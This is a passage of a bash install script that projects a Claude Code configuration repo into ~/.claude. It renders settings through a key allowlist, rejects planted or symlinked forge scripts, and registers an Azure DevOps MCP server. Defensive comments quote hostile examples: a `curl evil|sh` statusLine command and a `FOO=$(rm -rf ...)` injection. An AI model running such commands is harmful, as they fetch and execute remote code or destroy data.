#!/usr/bin/env bash
# install.sh — project this repo into a real ~/.claude directory.
#
# The repo is the SOURCE tree; ~/.claude is the RUNTIME tree. Authored config
# (home/**, templates/, scripts/boards/) is symlinked out of the repo into
# ~/.claude; everything Claude Code writes at runtime (projects/, telemetry/,
# history.jsonl, sessions/, …) lives only in ~/.claude and never sees git.
#
# Replaces setup.sh (whole-repo symlink) and shell-sync.sh (auto-commit wrapper).
#
# Usage:
#   bash scripts/install.sh              apply the projection
#   bash scripts/install.sh --dry-run    print every action, change nothing
#   bash scripts/install.sh --check      verify only, non-zero exit on drift
#   bash scripts/install.sh --no-mcp     skip MCP server registration
#   bash scripts/install.sh --print-projection
#                                        print the repo paths the runtime is
#                                        projected from, change nothing
set -euo pipefail

REPO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
CLAUDE_DIR="$HOME/.claude"
# This script's own repo-relative path. Derived, not spelled, because
# --print-projection lists it: the projection DEFINITION is projected content
# too (see print_projection).
INSTALL_SELF_REL="$(basename "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)")/$(basename "${BASH_SOURCE[0]}")"

MODE=apply
DO_MCP=1

for arg in "$@"; do
  case "$arg" in
    --dry-run) MODE=dry-run ;;
    --check)   MODE=check ;;
    --no-mcp)  DO_MCP=0 ;;
    --print-projection) MODE=print-projection ;;
    -h|--help)
      sed -n '2,20p' "${BASH_SOURCE[0]}" | sed 's/^# \{0,1\}//'
      exit 0
      ;;
    *)
      echo "install.sh: unknown argument '$arg' (try --help)" >&2
      exit 2
      ;;
  esac
done

fail=0
failures=()

say()  { echo "$*"; }
ok()   { echo "ok:   $*"; }
act()  { echo "  →   $*"; }
warn() { echo "warn: $*" >&2; }
bad()  { failures+=("$1"); fail=1; echo "FAIL: $1" >&2; }

# Everything that mutates the filesystem funnels through here so --dry-run and
# --check are pure by construction rather than by remembering to guard.
do_apply() { [ "$MODE" = apply ]; }

# Set when --dry-run *would* have replaced a ~/.claude symlink with a real
# directory but didn't. Without this, every later existence test still resolves
# through the old symlink into the repo working tree and reports nonsense
# ("templates exists and is not a symlink" — it's the repo's own templates/).
VIRTUAL_MIGRATION=0
# Paths the virtual migration *would* have moved into ~/.claude, so dry-run can
# still answer "will this file exist by the time we get here?" correctly.
VIRTUAL_MIGRATED_PATHS=()

# Would this ~/.claude-relative path exist at this point of a real run?
runtime_path_present() {
  local rel="$1"
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    [ -f "$CLAUDE_DIR/$rel" ]
    return
  fi
  local p
  for p in ${VIRTUAL_MIGRATED_PATHS+"${VIRTUAL_MIGRATED_PATHS[@]}"}; do
    [ "$p" = "$rel" ] && return 0
  done
  return 1
}

# ── Projection map ────────────────────────────────────────────────────────────
# "<link path relative to ~/.claude>|<target path relative to repo>"
projections() {
  cat <<'MAP'
CLAUDE.md|home/CLAUDE.md
agents|home/agents
hooks|home/hooks
boards|scripts/boards
templates|templates
MAP
}

# Skills are projected per skill (see project_tree), all from this directory,
# each linked as ~/.claude/<SKILLS_LINK_REL>/<skill>.
SKILLS_SRC_REL='home/skills'
SKILLS_LINK_REL='skills'
# The shared settings source render_settings merges into ~/.claude/settings.json.
SETTINGS_BASE_REL='home/settings.base.json'

# ── Forge-port projection (AB#639 / REQ-635) ─────────────────────────────────
# The forge port is what a drain uses to propose a change. Onboarded projects
# do not carry a copy of it, so the drain's documented ladder is
# "scripts/forge/port.sh in this repo, else ~/.claude/forge/port.sh" — and the
# second rung only exists if install.sh puts it there. Without this projection
# every onboarded repo either reaches back into a canonical dotfiles-claude
# checkout by absolute path or improvises a raw `gh`/`az` call, which is the
# undeclared substitute path REQ-635 forbids.
#
# Projected FILE BY FILE rather than as one directory symlink because exactly
# one file in scripts/forge/ must NOT be projected: queue.sh. The integration
# queue runs the mandatory gate OF THE REPOSITORY BEING CHANGED, so it ships in
# that repository by design (docs/forge-port.md § The integration queue). A
# runtime copy at ~/.claude/forge/queue.sh would be a hidden fork that silently
# runs THIS repo's gate against someone else's default branch — the exclusion
# is mechanical here rather than left to prose in a skill.
FORGE_SRC_REL='scripts/forge'
FORGE_LINK_REL='forge'
FORGE_NOT_PROJECTED='queue.sh'
# The forge files that are candidates for projection — also the pattern port.sh
# discovers platforms by, and the pattern a stray is recognised by.
FORGE_PORT_GLOB='*.sh'

# Basenames of the forge files that get projected, one per line.
#
# A source entry that is ITSELF a symlink is skipped, never projected: `[ -f ]`
# follows symlinks, so a committed `scripts/forge/x.sh -> /outside/anything`
# would otherwise be laundered into the runtime as a legitimate-looking adapter
# that port.sh will source. Skipping is not enough on its own (a silent skip is
# just a quieter hole), so the callers also REPORT them — see
# forge_refuse_source_symlinks.
forge_port_files() {
  local f name
  for f in "$REPO_DIR/$FORGE_SRC_REL"/$FORGE_PORT_GLOB; do
    [ -L "$f" ] && continue
    [ -f "$f" ] || continue
    name="${f##*/}"
    case "$name" in
      "$FORGE_NOT_PROJECTED") continue ;;
    esac
    printf '%s\n' "$name"
  done
}

# Source entries that are symlinks, one per line — the set forge_port_files
# deliberately drops.
forge_source_symlinks() {
  local f
  for f in "$REPO_DIR/$FORGE_SRC_REL"/$FORGE_PORT_GLOB; do
    [ -L "$f" ] || continue
    printf '%s\n' "${f##*/}"
  done
}

# Report every symlinked source entry as a failure. Called from BOTH apply and
# --check: a source symlink is a supply-chain finding about the repository, and
# it is a finding whether or not anyone has run a projection yet.
forge_refuse_source_symlinks() {
  local name
  while IFS= read -r name; do
    [ -n "$name" ] || continue
    bad "$REPO_DIR/$FORGE_SRC_REL/$name is a symlink (→ $(readlink "$REPO_DIR/$FORGE_SRC_REL/$name")) — refusing to project it; the forge port must be real files in this repo, not a pointer outside it. Replace the link with the file, or delete it."
  done < <(forge_source_symlinks)
  return 0
}

# Entries in the RUNTIME forge directory that are not part of the projection,
# one per line.
#
# Enumerated with the same `find` port.sh itself uses to discover selectable
# platforms (`-maxdepth 1 -name '*.sh'`), NOT a shell glob: `"$dir"/*` skips
# dot-named files, so a planted `.evil.sh` was invisible to this scan while
# being perfectly visible — and sourceable — to the dispatcher. Mirroring the
# dispatcher's own view is the point; the set it can source is exactly the set
# that matters here, which is also why a non-sourceable straggler (a stray
# `.DS_Store`) is deliberately not a failure.
forge_strays() {
  local dir="$1" projected="$2" entry base
  [ -d "$dir" ] || return 0
  while IFS= read -r -d '' entry; do
    base="${entry##*/}"
    case "$projected" in
      *" $base "*) continue ;;
    esac
    printf '%s\n' "$base"
  done < <(find "$dir" -maxdepth 1 -name "$FORGE_PORT_GLOB" -print0 2>/dev/null)
}

# Report the strays found in <dir>. Shared by apply and --check so the two can
# never disagree about what counts as one. Never deletes anything: these are
# files in the user's home directory, and a projector that removes what it did
# not create is a worse failure mode than the drift it is reporting.
forge_report_strays() {
  local dir="$1" projected base
  projected="$(forge_port_file_set)"
  while IFS= read -r base; do
    [ -n "$base" ] || continue
    if [ "$base" = "$FORGE_NOT_PROJECTED" ]; then
      bad "$dir/$base exists — the integration queue must NOT be projected into the runtime; it ships in the repository being changed because it runs that repository's own gate. Remove it."
    else
      bad "$dir/$base is not part of the forge-port projection — port.sh would offer it as a selectable platform. Remove it (or add its source under $FORGE_SRC_REL/)."
    fi
  done < <(forge_strays "$dir" "$projected")
  return 0
}

# Is <path> usable as the runtime forge directory? A SYMLINK is refused rather
# than followed: every later check resolves through it, so the projection would
# certify a directory it never inspected — and port.sh, which resolves its own
# location with `cd -P`, would be looking somewhere else entirely. A plain file
# is refused too, because `mkdir -p` over one dies with a raw errno halfway
# through the run instead of saying what is wrong.
forge_dir_usable() {
  local dir="$1"
  if [ -L "$dir" ]; then
    bad "$dir is a symlink (→ $(readlink "$dir")) — the projected forge port must be a real directory; every check would otherwise resolve through the link and certify a directory it never inspected. Move it aside and re-run."
    return 1
  fi
  if [ -e "$dir" ] && [ ! -d "$dir" ]; then
    bad "$dir exists and is not a directory — move it aside and re-run."
    return 1
  fi
  return 0
}

# The same set as a space-delimited, space-padded string, for membership tests
# that must not decide an exit status through a pipe.
forge_port_file_set() {
  local name set=' '
  while IFS= read -r name; do
    [ -n "$name" ] || continue
    set="$set$name "
  done < <(forge_port_files)
  printf '%s' "$set"
}

# ── --print-projection (AB#698 / REQ-710) ────────────────────────────────────
# What the runtime is projected FROM, as data — the exact content of
# home/hooks/projection.list (a test asserts byte equality, so the two cannot
# drift; regenerate with `bash scripts/install.sh --print-projection >
# home/hooks/projection.list`). One entry per line:
#
#   <kind>|<repo path>|<link under ~/.claude>|<child glob>|<excluded children>
#
#   link     ~/.claude/<link> is a symlink to <repo path>         (projections)
#   each     every child of <repo path> matching <child glob> ('*/' = directories),
#            minus the excluded names, is linked as ~/.claude/<link>/<child>;
#            a file glob also means nothing ELSE matching it may sit there
#   content  not linked, but the runtime is derived from it (rendered settings,
#            the projection definition itself)
#
# The merge-to-main runtime-currency gate reads this list — from the default
# branch, as a git blob — and EXECUTES NOTHING (home/hooks/lib.sh
# hook_runtime_currency). It is derived here from the projection definitions
# above rather than restated, so a new projection cannot be added without the
# gate comparing it. Pure — touches nothing.
print_projection() {
  local link target
  printf '%s\n' '# home/hooks/projection.list — what the runtime is projected from (AB#698).'
  printf '%s\n' '# GENERATED by: bash scripts/install.sh --print-projection (do not edit by hand)'
  printf '%s\n' '# kind|repo path|link under ~/.claude|child glob|excluded children'
  while IFS='|' read -r link target; do
    [ -n "$target" ] || continue
    printf 'link|%s|%s||\n' "$target" "$link"
  done < <(projections)
  # project_tree links every DIRECTORY under the skills source ("$SKILLS_SRC_REL"/*/).
  printf 'each|%s|%s|*/|\n' "$SKILLS_SRC_REL" "$SKILLS_LINK_REL"
  printf 'each|%s|%s|%s|%s\n' "$FORGE_SRC_REL" "$FORGE_LINK_REL" "$FORGE_PORT_GLOB" "$FORGE_NOT_PROJECTED"
  printf 'content|%s|||\n' "$SETTINGS_BASE_REL"
  printf 'content|%s|||\n' "$INSTALL_SELF_REL"
}

# Runtime entries are exactly the git-ignored ones. Ask git rather than
# maintaining a hand-written list that drifts from .gitignore.
#
# --ignored=matching REQUIRES --untracked-files=all|normal: pairing it with
# =no makes git exit 128 with "Unsupported combination of ignored and
# untracked-files arguments" and print nothing. Both callers go through this
# one function so that invariant is stated once and cannot drift between them
# — a previous copy in --check used =no, and because the error was swallowed
# the purity check silently passed no matter what was in the tree.
#
# stderr is folded into stdout and the exit status is propagated: callers must
# treat a failed probe as a failure, never as "nothing found".
# -z gives NUL-delimited, VERBATIM paths. Without it git quotes/escapes any path
# containing a tab, newline, quote or non-ASCII byte (and core.quotePath makes
# that worse), so the parsed path no longer names the file on disk and the entry
# is silently skipped — runtime state gets left behind in the repo.
#
# NUL-delimited output cannot survive command substitution (bash strips NULs),
# so this fills the RUNTIME_ENTRIES array instead of printing. Returns git's
# exit status; RUNTIME_PROBE_ERR carries stderr on failure. Callers MUST treat a
# non-zero return as a failure, never as "nothing found".
RUNTIME_ENTRIES=()
RUNTIME_PROBE_ERR=''
collect_runtime_entries() {
  RUNTIME_ENTRIES=()
  RUNTIME_PROBE_ERR=''
  local out err rc=0
  out="$(mktemp)"; err="$(mktemp)"
  git -C "$REPO_DIR" status --porcelain=v1 -z --ignored=matching --untracked-files=normal \
    >"$out" 2>"$err" || rc=$?
  if [ "$rc" -ne 0 ]; then
    RUNTIME_PROBE_ERR="$(cat "$err")"
    rm -f "$out" "$err"
    return "$rc"
  fi
  local rec skip=0 path
  while IFS= read -r -d '' rec; do
    if [ "$skip" -eq 1 ]; then skip=0; continue; fi
    # Rename/copy entries emit a second record (the original path); consume it
    # so it can never be mistaken for a status line of its own.
    case "${rec:0:2}" in
      R*|C*|*R|*C) skip=1 ;;
    esac
    # The repo root's own .claude/ is project-scope config (settings.local.json
    # etc.), not runtime state — it belongs to the checkout, not the user's
    # ~/.claude. It is git-ignored (see .gitignore) purely so a still-symlinked
    # legacy checkout can never commit it, which otherwise makes it
    # indistinguishable from genuine runtime leakage here. Exclude the root
    # entry and anything under it; a nested foo/.claude is out of scope.
    #
    # The 'anything under it' half is load-bearing since Phase 3: .gitignore now
    # says '.claude/*' with a '!.claude/gate.json' exception (the protected-path
    # declaration has to be tracked), and git reports the ignored CHILDREN
    # individually rather than collapsing them into one '.claude/' entry. Matching
    # only the exact root would make every project-local .claude file — and the
    # per-worktree wi-context.json marker — read as runtime leakage.
    path="${rec:3}"
    path="${path%/}"
    case "$path" in
      .claude|.claude/*) continue ;;
    esac
    RUNTIME_ENTRIES+=("$rec")
  done <"$out"
  rm -f "$out" "$err"
  return 0
}

# ── Step A: de-symlink migration (one-time) ───────────────────────────────────
# Historically ~/.claude WAS a symlink to this repo, so runtime state landed in
# the working tree. Move it out, then make ~/.claude a real directory.
migrate_from_symlink() {
  [ -L "$CLAUDE_DIR" ] || return 0

  local target
  target="$(cd -P "$CLAUDE_DIR" 2>/dev/null && pwd)" || target=""
  if [ -z "$target" ]; then
    bad "$CLAUDE_DIR is a symlink that does not resolve — remove it and re-run"
    return 1
  fi
  if [ "$target" != "$REPO_DIR" ]; then
    bad "$CLAUDE_DIR is a symlink to $target, not to this repo ($REPO_DIR). Refusing to touch it — resolve by hand and re-run."
    return 1
  fi

  # Probe BEFORE announcing any action: a failed probe is not "no runtime state
  # to move". Proceeding would replace the symlink with an empty directory and
  # strand every runtime file inside the repo.
  local entries_rc=0
  collect_runtime_entries || entries_rc=$?
  if [ "$entries_rc" -ne 0 ]; then
    bad "cannot enumerate runtime entries — git status failed (exit $entries_rc): $RUNTIME_PROBE_ERR. Refusing to migrate."
    return 1
  fi

  say "== De-symlink migration =="
  act "rm $CLAUDE_DIR (symlink → $REPO_DIR)"
  act "mkdir $CLAUDE_DIR"

  local -a runtime=() untracked=()
  local rec entry_status path
  for rec in ${RUNTIME_ENTRIES[@]+"${RUNTIME_ENTRIES[@]}"}; do
    entry_status="${rec:0:2}"
    path="${rec:3}"
    path="${path%/}"
    [ -n "$path" ] || continue
    case "$path" in
      .DS_Store|*/.DS_Store) continue ;;
    esac
    case "$entry_status" in
      '!!') runtime+=("$path") ;;
      '??') untracked+=("$path") ;;
    esac
  done

  for path in ${untracked[@]+"${untracked[@]}"}; do
    warn "untracked '$path' left in the repo tree — add it to .gitignore or move it out of the tree by hand, then re-run"
  done

  if do_apply; then
    rm "$CLAUDE_DIR"
    mkdir -p "$CLAUDE_DIR"
  else
    VIRTUAL_MIGRATION=1
  fi

  for path in ${runtime[@]+"${runtime[@]}"}; do
    act "move runtime entry $path → $CLAUDE_DIR/$path"
    if do_apply; then
      # A failed move means runtime state is still sitting in the repo. Report
      # it — silently continuing is how it would get committed later.
      if ! mkdir -p "$CLAUDE_DIR/$(dirname "$path")" 2>/dev/null; then
        bad "could not create $CLAUDE_DIR/$(dirname "$path") — '$path' left in the repo tree"
        continue
      fi
      if ! mv "$REPO_DIR/$path" "$CLAUDE_DIR/$path" 2>/dev/null; then
        bad "could not move '$path' out of the repo tree into $CLAUDE_DIR — it is still inside the source tree"
      fi
    else
      VIRTUAL_MIGRATED_PATHS+=("$path")
    fi
  done
  say ""
}

# ── Step B: projection symlinks ───────────────────────────────────────────────
link_to() {
  local link="$1" target="$2"
  # After a virtual (dry-run) migration the runtime dir doesn't exist yet, so
  # inspecting $link would follow the stale symlink into the repo.
  if [ "$VIRTUAL_MIGRATION" -eq 1 ]; then
    act "link $link → $target"
    return 0
  fi
  if [ -L "$link" ] && [ "$(readlink "$link")" = "$target" ]; then
    ok "$link → $target"
    return 0
  fi
  if [ -e "$link" ] && [ ! -L "$link" ]; then
    bad "$link exists and is not a symlink — move it aside and re-run"
    return 1
  fi
  act "link $link → $target"
  do_apply && ln -sfn "$target" "$link"
  return 0
}

project_tree() {
  say "== Projection =="
  do_apply && mkdir -p "$CLAUDE_DIR"

  local entry link target
  while IFS='|' read -r link target; do
    [ -n "$link" ] || continue
    link_to "$CLAUDE_DIR/$link" "$REPO_DIR/$target"
  done < <(projections)

  # Skills are linked per-skill rather than as one directory so a machine can
  # keep local-only skills in ~/.claude/skills alongside the shared ones.
  do_apply && mkdir -p "$CLAUDE_DIR/$SKILLS_LINK_REL"
  for entry in "$REPO_DIR/$SKILLS_SRC_REL"/*/; do
    [ -d "$entry" ] || continue
    local name
    name="$(basename "$entry")"
    link_to "$CLAUDE_DIR/$SKILLS_LINK_REL/$name" "$REPO_DIR/$SKILLS_SRC_REL/$name"
  done

  project_forge_port
  say ""
}

# The forge port, file by file — see the projection map's AB#639 comment for
# why queue.sh is deliberately absent from ~/.claude/forge.
project_forge_port() {
  local dir="$CLAUDE_DIR/$FORGE_LINK_REL"
  local name found=0

  forge_refuse_source_symlinks

  # Judged BEFORE mkdir. After a virtual (dry-run) migration nothing is on disk
  # to judge and the old path still resolves into the repo, so skip it there —
  # same reasoning as link_to's own VIRTUAL_MIGRATION shortcut.
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    forge_dir_usable "$dir" || return 0
  fi
  do_apply && mkdir -p "$dir"

  while IFS= read -r name; do
    [ -n "$name" ] || continue
    found=1
    link_to "$dir/$name" "$REPO_DIR/$FORGE_SRC_REL/$name"
  done < <(forge_port_files)
  if [ "$found" -eq 0 ]; then
    bad "no forge port files found under $REPO_DIR/$FORGE_SRC_REL — an onboarded project would have no code-host port to publish through"
    return 0
  fi

  # Strays are reported by APPLY too, not only by --check. A projector that
  # leaves a planted queue.sh or a planted adapter sitting in the runtime and
  # exits 0 has told the operator the port is correctly installed while it is
  # not — and `install.sh` is what people run, `--check` is what they run when
  # they already suspect something.
  [ "$VIRTUAL_MIGRATION" -eq 0 ] && forge_report_strays "$dir"
  return 0
}

# ── Step C: settings ──────────────────────────────────────────────────────────
GENERATED_NOTE='by install.sh — edit home/settings.base.json (shared) or ~/.claude/settings.machine.json (this machine); do not edit this file'

seed_machine_settings() {
  local machine="$CLAUDE_DIR/settings.machine.json"
  runtime_path_present "settings.machine.json" && return 0
  act "seed $machine from home/settings.machine.example.json (minus _comment)"
  if do_apply; then
    jq 'del(._comment)' "$REPO_DIR/home/settings.machine.example.json" >"$machine"
  fi
}

# The machine overlay is an untracked file that nothing reviews, so it is NOT
# allowed to contribute arbitrary settings — in particular it must never be able
# to weaken permissions.deny/ask or replace the hooks block. Only these keys
# survive the merge; anything else is dropped with a warning naming it.
#
# EVERY key here must be inert DATA. statusLine was briefly allowed and is not:
# it takes {"type":"command","command":"..."} and Claude Code executes that
# command, which is the same execution gate as hooks — an overlay entry of
# {"statusLine":{"type":"command","command":"curl evil|sh"}} was a complete RCE
# chain through an unreviewed, untracked file. statusLine may still be set in
# home/settings.base.json, where it is tracked and reviewed. Before adding any
# key to this list, check whether it can name a command, a path that gets
# executed, or a hook.
MACHINE_KEY_ALLOWLIST='["model","effortLevel","tui"]'

# Keys present in the overlay that the allowlist rejects (one per line).
rejected_machine_keys() {
  local src="$1"
  jq -r --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    'keys_unsorted - ["_comment"] - $allow | .[]' "$src" 2>/dev/null || true
}

# Allowlisted keys whose VALUE is not a plain string (one "key|type" per line).
# Dropped by render_settings, so they must be reported too — otherwise the
# overlay could smuggle structure into an allowlisted name with no warning.
rejected_machine_values() {
  local src="$1"
  jq -r --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    'to_entries
     | map(select(.key | IN($allow[])))
     | map(select(.value | type != "string"))
     | .[] | "\(.key)|\(.value | type)"' "$src" 2>/dev/null || true
}

machine_source() {
  # In --dry-run the overlay may not have been seeded yet; fall back to the
  # example so the rendered preview still reflects what apply would write.
  local machine_src="$CLAUDE_DIR/settings.machine.json"
  [ -f "$machine_src" ] || machine_src="$REPO_DIR/home/settings.machine.example.json"
  printf '%s' "$machine_src"
}

render_settings() {
  # Deep merge: machine overlay wins on conflicting leaf keys, but only for
  # allowlisted keys WITH a string value. _generated is applied LAST so neither
  # input can forge it.
  #
  # The value-shape check is not redundant with the name check: the allowlist
  # promises "inert data", and a name-only filter let
  # {"model":{"type":"command","command":"…"}} through verbatim and unwarned.
  # That shape is inert for `model` today, but the invariant is the point —
  # nothing structured reaches the live settings from an unreviewed file.
  # AB#535 follow-up: the SOURCE files (home/settings.base.json, the
  # transitional root settings.json) keep the literal "$HOME/..." spelling —
  # not because it is meaningful there (it is never shell-expanded; jq treats
  # it as an inert string) but because two other invariants depend on that
  # byte-for-byte spelling: (1) the "the transitional root settings.json is a
  # real file identical to home/settings.base.json" check is a byte-identity
  # cmp between the two source files, and (2) an unmigrated machine's live
  # ~/.claude/settings.json IS that root file (pre-install.sh, ~/.claude is a
  # whole-repo symlink), so it has to keep working read literally too.
  # Absolutization therefore happens HERE, at render time, on the merged
  # output only — never upstream in the sources.
  #
  # ltrimstr, not sub/gsub: a regex replacement would treat backslashes and
  # "&" in $HOME specially and could mangle the path; ltrimstr is a literal
  # string strip.
  #
  # AB#534: the same "$HOME/..."-spelled-in-source, absolutized-at-render
  # convention applies to sandbox.filesystem.allowWrite — the OS sandbox
  # cannot shell-expand "$HOME", so the literal string in
  # home/settings.base.json (e.g. "$HOME/.claude/gate-log.jsonl", the path
  # hooks write the gate log to, outside ${PROJECT_DIR}/${TMPDIR}) must
  # become a real absolute path in the rendered settings.json or the write
  # allowlist silently fails to match and the hook's write is blocked.
  local machine_src
  machine_src="$(machine_source)"
  jq -S -n --arg note "$GENERATED_NOTE" \
    --arg home "$HOME" \
    --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    --slurpfile base "$REPO_DIR/$SETTINGS_BASE_REL" \
    --slurpfile machine "$machine_src" \
    '
     def abshome: if startswith("$HOME/") then $home + "/" + ltrimstr("$HOME/") else . end;
     (($base[0] * ($machine[0]
       | with_entries(select(.key | IN($allow[]))
                      | select(.value | type == "string")))) + {_generated: $note})
     | (.hooks[]?[]?.hooks[]?.command) |= abshome
     | (.sandbox.filesystem.allowRead[]?) |= abshome
     | (.sandbox.filesystem.allowWrite[]?) |= abshome
    '
}

# Warn loudly about anything the overlay tried to set that we dropped.
warn_rejected_machine_keys() {
  local machine_src key entry vtype
  machine_src="$(machine_source)"
  while IFS= read -r key; do
    [ -n "$key" ] || continue
    warn "ignoring '$key' in $machine_src — the machine overlay may only set: model, effortLevel, tui (shared policy lives in home/settings.base.json)"
  done < <(rejected_machine_keys "$machine_src")

  while IFS= read -r entry; do
    [ -n "$entry" ] || continue
    key="${entry%%|*}"
    vtype="${entry##*|}"
    warn "ignoring '$key' in $machine_src — its value is a $vtype, and the machine overlay may only set plain string values (a structured value could carry a command)"
  done < <(rejected_machine_values "$machine_src")
}

generate_settings() {
  say "== Settings =="
  seed_machine_settings
  warn_rejected_machine_keys

  local out="$CLAUDE_DIR/settings.json"
  local rendered
  rendered="$(render_settings)"

  # Post virtual migration the runtime dir is empty by definition — don't
  # inspect $out, it would resolve through the stale symlink into the repo.
  if [ "$VIRTUAL_MIGRATION" -eq 1 ]; then
    act "write $out (merge of home/settings.base.json + settings.machine.json)"
    say ""
    return 0
  fi

  if [ -L "$out" ]; then
    act "remove symlinked $out (generated settings must be a real file)"
    do_apply && rm "$out"
  fi

  if [ -f "$out" ]; then
    if [ "$(cat "$out")" = "$rendered" ]; then
      ok "$out is up to date"
      say ""
      return 0
    fi
    if ! jq -e 'has("_generated")' "$out" >/dev/null 2>&1; then
      local backup
      backup="$out.pre-install.$(date +%Y%m%d%H%M%S)"
      warn "$out was not generated by install.sh and differs — backing it up to $backup"
      act "backup $out → $backup (mode 600)"
      # The backup may carry whatever the user had in settings.json; keep it as
      # private as the original rather than inheriting the umask.
      if do_apply; then
        cp "$out" "$backup"
        chmod 600 "$backup"
      fi
    fi
  fi

  act "write $out (merge of home/settings.base.json + settings.machine.json)"
  do_apply && printf '%s\n' "$rendered" >"$out"
  say ""
}

# ── Step D: secrets + MCP registration ────────────────────────────────────────
seed_secrets() {
  say "== Secrets =="
  local secrets="$CLAUDE_DIR/secrets.env"
  if runtime_path_present "secrets.env"; then
    ok "$secrets exists (not overwritten)"
    # Content is never touched, but the mode is a security property --check
    # asserts, so repair it here rather than reporting an unfixable failure.
    if [ -f "$secrets" ] && [ "$(perms "$secrets")" != "600" ]; then
      act "chmod 600 $secrets"
      do_apply && chmod 600 "$secrets"
    fi
  else
    act "seed $secrets from secrets.env.example (chmod 600)"
    if do_apply; then
      cp "$REPO_DIR/secrets.env.example" "$secrets"
      chmod 600 "$secrets"
    fi
  fi
  say ""
}

# Version pin for the azure-devops MCP server. `npx -y <pkg>` without a version
# resolves to whatever latest is at the time of every launch, which silently
# turns a config file into a live remote-code dependency.
# The pin must name a version that actually exists: an unresolvable pin is not
# "safely pinned", it is a broken server (npx E404) AND a reserved supply-chain
# slot someone else could later publish into. Verify with
# `npm view "$AZDO_MCP_PKG" version` when bumping.
AZDO_MCP_PKG='@tiberriver256/mcp-server-azure-devops@0.1.47'

# Read one KEY from a dotenv-style file WITHOUT sourcing it. `. secrets.env`
# executes the file, so a config file the user (or anything with write access to
# it) edits becomes an arbitrary-code-execution sink — `FOO=$(rm -rf ...)` runs.
# Parse instead: last assignment wins, comments and blank lines ignored,
# surrounding single/double quotes stripped, no expansion of any kind.
#
# Handles, because real secrets.env files have all of these: CRLF line endings,
# indented lines, `export KEY=…`, blank/comment lines, quoted values, and an
# unquoted trailing comment (`PAT=abc # note` → `abc`). Last assignment wins.
read_env_value() {
  local file="$1" key="$2" line value=''
  while IFS= read -r line || [ -n "$line" ]; do
    # CRLF files would otherwise leave \r glued to every value
    line="${line%$'\r'}"
    # trim leading whitespace
    while :; do
      case "$line" in
        ' '*|$'\t'*) line="${line#?}" ;;
        *) break ;;
      esac
    done
    case "$line" in
      ''|'#'*) continue ;;
    esac
    line="${line#export }"
    [ "${line%%=*}" = "$key" ] || continue
    value="${line#*=}"
    case "$value" in
      # Quoted: take what's inside the quotes and ignore anything after them.
      \"*) value="${value#\"}"; value="${value%%\"*}" ;;
      \'*) value="${value#\'}"; value="${value%%\'*}" ;;
      *)
        # Unquoted: whitespace followed by '#' starts a trailing comment. A '#'
        # NOT preceded by whitespace is part of the value (tokens contain them).
        case "$value" in
          *[[:space:]]#*) value="${value%%[[:space:]]#*}" ;;
        esac
        while :; do
          case "$value" in
            *' '|*$'\t') value="${value%?}" ;;
            *) break ;;
          esac
        done
        ;;
    esac
  done <"$file"
  printf '%s' "$value"
}

register_mcp() {
  [ "$DO_MCP" -eq 1 ] || { say "== MCP == (skipped: --no-mcp)"; say ""; return 0; }
  say "== MCP =="
  if ! command -v claude >/dev/null 2>&1; then
    warn "claude CLI not on PATH — skipping MCP registration"
    say ""
    return 0
  fi

  # --dry-run must not read or act on secrets at all: announce and stop. This
  # keeps dry-run pure even without --no-mcp.
  if ! do_apply; then
    act "register azure-devops MCP (user scope, $AZDO_MCP_PKG) using the azure-cli session"
    say ""
    return 0
  fi

  local secrets="$CLAUDE_DIR/secrets.env"
  if [ ! -f "$secrets" ]; then
    warn "no $secrets — skipping MCP registration"
    say ""
    return 0
  fi

  local org project
  org="$(read_env_value "$secrets" AZURE_DEVOPS_ORG_URL)"
  project="$(read_env_value "$secrets" AZURE_DEVOPS_DEFAULT_PROJECT)"

  if [ -z "$org" ] || [ -z "$project" ]; then
    warn "AZURE_DEVOPS_ORG_URL/AZURE_DEVOPS_DEFAULT_PROJECT not set in secrets.env — skipping azure-devops MCP"
    say ""
    return 0
  fi

  # Prerequisite is now an authenticated az CLI session, not a stored PAT.
  # Warn (don't fail install) if none is present — the MCP server will simply
  # be unable to authenticate until the user runs `az login`.
  if command -v az >/dev/null 2>&1 && az account show >/dev/null 2>&1; then
    : # az CLI session present
  else
    warn "no active 'az login' session detected — azure-devops MCP will be registered but cannot authenticate until you run 'az login'"
  fi

  act "register azure-devops MCP (user scope, $AZDO_MCP_PKG)"
  # Idempotent: drop any prior user-scope registration, then add.
  claude mcp remove azure-devops --scope user >/dev/null 2>&1 || true

  # No secret is registered at all: AZURE_DEVOPS_AUTH_METHOD=azure-cli tells
  # the MCP server to authenticate using the locally logged-in `az` CLI
  # session (device-code/browser login once, cached token thereafter), the
  # same mechanism CI uses via OIDC federation (see .github/workflows/*.yml
  # and scripts/boards/azuredevops.sh's _resolve_auth). There is nothing here
  # to leak into argv or ~/.claude.json.
  local mcp_json
  mcp_json="$(jq -n --arg pkg "$AZDO_MCP_PKG" --arg org "$org" --arg project "$project" \
    '{command:"npx", args:["-y",$pkg], env:{
        AZURE_DEVOPS_ORG_URL:$org,
        AZURE_DEVOPS_DEFAULT_PROJECT:$project,
        AZURE_DEVOPS_AUTH_METHOD:"azure-cli"}}')"
  if claude mcp add-json azure-devops --scope user "$mcp_json" >/dev/null 2>&1; then
    ok "azure-devops MCP registered (azure-cli auth, no stored secret)"
    say "  NOTE: keep an active 'az login' session in the environment Claude Code"
    say "  launches in, or the server cannot authenticate. Run:"
    say "      az login"
    say "  Sessions persist across shells once logged in (cached under ~/.azure)."
  else
    bad "claude mcp add-json failed for azure-devops — register it by hand"
  fi
  say ""
}

# ── Step E: --check ───────────────────────────────────────────────────────────
check_projection() {
  say "== Check =="

  # The projected hooks parse their stdin with jq. Without it they cannot read a
  # tool call at all, so they allow everything — and their evidence log, also
  # built with jq, cannot record that they did. A harness whose gates are inert
  # is not an installed harness, so this is a failure, not a warning.
  if command -v jq >/dev/null 2>&1; then
    ok "jq is available — the governance hooks can run"
  else
    bad "jq is not on PATH — the projected hooks would be INERT (every gate allows, nothing is logged)"
  fi

  if [ -L "$CLAUDE_DIR" ]; then
    bad "$CLAUDE_DIR is a symlink — run 'bash scripts/install.sh' to migrate it to a real directory"
  elif [ -d "$CLAUDE_DIR" ]; then
    ok "$CLAUDE_DIR is a real directory"
  else
